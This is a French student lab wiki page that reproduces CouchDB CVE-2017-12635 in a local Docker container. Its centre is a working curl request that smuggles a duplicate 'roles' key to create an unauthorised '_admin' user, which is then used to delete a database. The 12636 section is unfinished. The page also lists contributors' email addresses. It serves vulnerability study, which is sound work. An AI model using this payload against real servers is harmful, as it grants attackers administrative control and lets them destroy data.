Welcome to the Etude_Faille_CVE_12636 wiki!
# Etude_Faille_CVE_12635 & 12636
Travail réalisé dans le cadre du certificat SEOC 2020/2021
- julien.roussely@sfr.fr 
- couliou.yannick@gmail.com 
- julien.raoux64@sfr.fr
- guillaume.clavel@laposte.net

## Etape 0 : Mise en place de l'environnement de travail
### A partir d'un Vagrant box
 - viardots /ensmagsecu
 Sur PC Ensimag via connection SSH

### Téléchargement du depot GITHUB sur votre machine virtuelle
   https://github.com/Guillaumeclavel/Etude_Faille_CVE_12636  
    /!\ Dépot Public : pas de droit accès à gérer 

## Extraction et positionnement dans le répertoire de travail 
   Extraction de l'archive dans le repertoire Home
 
## ETAPE 1 : Création du docker contenenat le serveur "couchdb"
### Lancement du docker-compose ou 
docker
`docker container run -d --name couchdb-sandbox -p 5984:5984 couchdb:1.6.1`

### Vérification de la création du serveur:
`curl -X GET http://localhost:5984`

## ETAPE 2 : Mise en en évidence de la faille 12635
### Vérification des base de données créée:
`curl -X GET http://localhost:5984/_all_dbs`

### Création d'une nouvelle base:
`curl -X PUT http://localhost:5984/records`

### Création du compte admin: 
`curl -X PUT http://localhost:5984/_config/admins/admin -d '"admin"'`  

log : admin, mdp : admin

### Creation d'une base:
`curl -X PUT http://localhost:5984/new_records`  
Pas bon car par le bon compte utilisateur.  

`curl -X PUT http://admin:admin@localhost:5984/new_records`
Fonctionnelle car utilisation du compte admin.

### Création d'un doc nouvel utilisateur admin avec la faille:
`curl -X PUT http://localhost:5984/_users/org.couchdb.user:guest \
    -H "Accept: application/json" \
    -H "Content-Type: application/json" \
    -d '{"name": "guest", "password": "guest", "roles": ["_admin"], "roles": [], "type": "user"}'`  

### Suppression du répertoire créer précédement:
`curl -X DELETE http://localhost:5984/new_records`
Ne fonctionne pas car pas de droit.

`curl -X DELETE http://guest:guest@localhost:5984/new_records`  
Fonctionne car utilisation d'un compte admin créé précédement (Escalade de privilege)
## ETAPE 3 : Exploitation de la faille 12636
suppression (Je n'y arrive pas)
docker images pour voir les dockers
docker stop 4138cbdb4df8 pour stopper le docker concerné
docker container rm 4138cbdb4df8 pour supprimer
